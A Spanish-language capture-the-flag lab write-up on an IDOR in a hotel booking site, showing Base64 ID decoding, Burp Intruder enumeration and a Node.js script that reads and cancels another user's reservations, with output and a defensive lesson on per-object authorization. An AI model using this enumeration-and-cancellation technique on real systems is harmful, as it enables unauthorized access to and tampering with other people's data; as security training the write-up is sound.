# Challenge — Reservas de hotel (IDOR sobre identificadores en Base64)

## Consigna

Estoy autenticada como **lucia** en un sistema de reservas de hotel. El objetivo es, con la máxima discreción, **anular únicamente las reservas del usuario `esteban`**. Cualquier cancelación que afecte a otros usuarios (que no sean `esteban` ni mías) invalida el intento.

- Sólo deben cancelarse reservas cuyo titular sea `esteban`.
- No tocar reservas de terceros.
- Mis propias reservas las puedo cancelar/reprogramar libremente.
- Evitar cambios evidentes en logs o campos públicos que delaten la intervención.

**Criterio de éxito:** el sistema debe mostrar que las reservas de `esteban` quedaron canceladas mientras el resto de usuarios conserva las suyas.

![Consigna del challenge](Reservas%20-%20consigna.png)

---

## Lo que me dieron

- Sitio: `https://chl-ab6e31f0-7022-4243-b584-a1fa28b7d0e1-reservas-hotel.softwareseguro.com.ar/`
- Una sesión ya iniciada como **lucia**. La única cookie de identificación es `cf_clearance` (Cloudflare delante de un backend Django).
- Un panel "Hola Lucía, acá están tus reservas" que **solo muestra mis reservas**. Las de `esteban` no aparecen por ningún lado en la interfaz — ese es el desafío: tengo que cancelar reservas que ni siquiera puedo ver.

---

## Resolución

### ¿Por qué hago esto?

La interfaz me deja cancelar solo *mis* reservas, pero eso es un control puramente **del lado del cliente**: la UI oculta las reservas ajenas, no el servidor. Si el backend identifica cada reserva por un ID y, al cancelar, **no valida que esa reserva me pertenezca**, entonces puedo cancelar la de cualquiera mandando la petición directamente. Esa es la esencia de un **IDOR (Insecure Direct Object Reference)**.

### 1. Interceptar el "Cancelar" legítimo

Con Burp interceptando, cancelé una de mis propias reservas y miré la petición. El botón dispara:

```
PATCH /reserva/MjA1MzAw?accion=cancelar
```

El tramo `MjA1MzAw` de la ruta parece un identificador opaco, pero es **Base64**:

```bash
echo -n 'MjA1MzAw' | base64 -d      # -> 205300
echo -n '205300'   | base64         # -> MjA1MzAw
```

Es decir: la referencia al objeto es simplemente el **ID numérico de la reserva codificado en Base64**. Codificar no es autorizar — es trivial de decodificar y enumerar. La respuesta confirma la cancelación y, de yapa, me devuelve el titular:

```json
{ "ok": true, "estado": "cancelada", "username": "lucia" }
```

![PATCH de cancelación: ID en Base64 + la respuesta devuelve el titular](Reservas%20-%20PATCH%20oraculo%20cancelar.png)

### 2. Conseguir un oráculo de lectura (sin cancelar)

El PATCH **cancela de verdad**, así que no sirve para averiguar de quién es cada reserva: si enumero con PATCH, cancelo a todo el mundo y pierdo el challenge. Necesito leer el titular **sin mutar**.

Probé un `GET` sobre el mismo recurso. Primero redirige (Django con `APPEND_SLASH`), y agregando la barra final devuelve el detalle completo:

```
GET /reserva/MjA1MzAw/      ->  301  Location: /reserva/MjA1MzAw/
GET /reserva/MjA1MzAw/      ->  200
{ "ok": true, "estado": "cancelada", "username": "lucia",
  "check_in": "2027-02-28", "check_out": "2027-03-03" }
```

Perfecto: **`GET /reserva/<base64(id)>/` me dice el `username` de cualquier reserva sin tocarla.** Ese es mi oráculo para separar las de `esteban` del resto antes de cancelar nada.

![GET como oráculo de lectura: devuelve username y estado sin mutar](Reservas%20-%20GET%20oraculo%20lectura.png)

### 3. Enumerar titulares con Burp Intruder

Mandé el `GET` al Intruder marcando el ID como posición, con **payload numérico** y una regla de **payload processing → Base64-encode** (así doy números planos y Burp los codifica). Con un **Grep - Match** de `esteban` las reservas del objetivo quedan marcadas en la tabla.

![Intruder: enumeración de IDs, varias reservas de esteban detectadas](Reservas%20-%20Intruder%20esteban.png)

El problema es que Burp **Community** limita la velocidad del Intruder y el rango es grande, así que la enumeración completa era lentísima. Pasé la lógica a un script.

### 4. El script (enumerar + cancelar)

Como no había Python en la máquina pero sí Node, lo escribí en **Node.js** (sin dependencias, `fetch` nativo). Tiene dos modos:

- **`scan`** — recorre un rango de IDs, los codifica en Base64, hace `GET` de lectura (no muta) y guarda en un CSV el titular y el estado de cada reserva. Lista al final los IDs de `esteban`.
- **`cancel`** — manda `PATCH /reserva/<base64(id)>/?accion=cancelar` **solo** sobre los IDs de `esteban` que no estén ya cancelados, y antes de contar cada uno como OK verifica que la respuesta diga `username=esteban` y `estado=cancelada`.

```javascript
const b64 = (n) => Buffer.from(String(n)).toString('base64');
const encPath = (n) => encodeURIComponent(b64(n));   // encodea / + = del base64

// --- lectura (oráculo, no muta) ---
async function leer(n) {
  const r = await fetch(`${BASE}/reserva/${encPath(n)}/`,
                        { method: 'GET', headers: HEADERS, redirect: 'follow' });
  return r.status === 200 ? await r.json() : { id: n, username: null, estado: null };
}

// --- cancelación (ojo con la BARRA FINAL antes del ?) ---
async function cancelar(n) {
  const r = await fetch(`${BASE}/reserva/${encPath(n)}/?accion=cancelar`,
                        { method: 'PATCH', headers: HEADERS });
  const d = await r.json();
  return r.status === 200 && d.username === 'esteban' && d.estado === 'cancelada';
}
```

> **Detalle clave — la barra final.** El primer intento de cancelación falló con **HTTP 500** en las 28 peticiones. El servidor corría con `DEBUG = True`, y el traceback de Django lo explicó todo:
>
> ```
> RuntimeError: You called this URL via PATCH, but the URL doesn't end in a slash
> and you have APPEND_SLASH set. Django can't redirect to the slash URL while
> maintaining PATCH data. Change your form to point to .../reserva/MjA0NTE2/?accion=cancelar
> ```
>
> Con `APPEND_SLASH=True`, Django quiere redirigir a la URL con barra, pero **no puede redirigir un PATCH** sin perder el método, así que lanza un 500. El GET redirige sin problema (por eso el oráculo funcionaba), pero el PATCH necesita la barra **antes del `?`**: `/reserva/<b64>/?accion=cancelar`. Agregada la barra, las 28 cancelaciones salieron a la primera. *(Bonus: ese `DEBUG=True` filtraba configuración interna, versiones y rutas del servidor — una vulnerabilidad extra de divulgación de información.)*

### 5. Ejecución

```bash
# Fase 1 — mapear titulares (solo GET, no cancela nada)
node idor_esteban.js scan 204000 206500

# Fase 2 — cancelar SOLO las de esteban
node idor_esteban.js cancel
```

El barrido cubrió todo el rango real de reservas (IDs válidos **204512–205326**, todo contenido en el rango escaneado), así que no quedó ninguna reserva sin mapear. Los extremos del rango eran de `lucia` y `maria`, confirmando que ninguna de `esteban` quedó cortada por el borde.

---

## Resultado

- **`esteban` tenía 31 reservas en total.** 3 ya estaban canceladas de antes → no las toqué. Las **28 activas** (confirmada/pendiente) se cancelaron, cada una verificada como `user=esteban` + `estado=cancelada`:

```
[OK] 204516 -> cancelada (user=esteban)
[OK] 204517 -> cancelada (user=esteban)
   ... (28 en total) ...
[OK] 205248 -> cancelada (user=esteban)

[*] Hecho. Canceladas OK: 28  |  con problemas: 0
```

IDs cancelados:

```
204516, 204517, 204518, 204519, 204520, 204521, 204522, 204523,
204524, 204525, 204526, 204562, 204642, 204658, 204687, 204759,
204785, 204840, 204901, 204932, 204968, 205005, 205041, 205058,
205129, 205163, 205166, 205248
```

El panel de Lucía confirma el desafío superado, con el código ganador:

![Desafío superado — código ganador en el panel de reservas](Captura%20de%20pantalla%20Reservas.png)

- **Código ganador:** `b6a2891ab0256e6a90cb6cddeb0c7e2c`

El juez marcó el laboratorio como resuelto:

![Flag correcta — Reservas de hotel resuelto](Reservas%20logrado.png)

- Desafío superado ✅

---

## Lo que deja el ejercicio

Toda la "seguridad" del sistema estaba en **esconder las reservas ajenas en la interfaz** y en **ofuscar el ID con Base64**. Ninguna de las dos cosas es un control de acceso:

- La UI que oculta datos no protege nada — el endpoint responde igual a cualquiera que arme la petición.
- Codificar un ID en Base64 (o hashearlo) no lo vuelve secreto si el valor original es un número chico y **enumerable**. Codificar no es autorizar.

La defensa real es **autorización por objeto**: antes de leer o cancelar una reserva, el servidor tiene que comprobar que `reserva.username == usuario_de_la_sesión` (o el permiso que corresponda) y devolver `403`/`404` de forma indistinguible para los recursos ajenos, en lugar de confiar en que nadie va a decodificar el identificador. Es el mismo patrón que el test de defensa .NET del Objetivo 4, visto ahora desde el lado del atacante.

Como yapa, el `DEBUG = True` en producción filtraba el traceback completo de Django con rutas, versiones y configuración — algo que nunca debería estar expuesto en un entorno real.
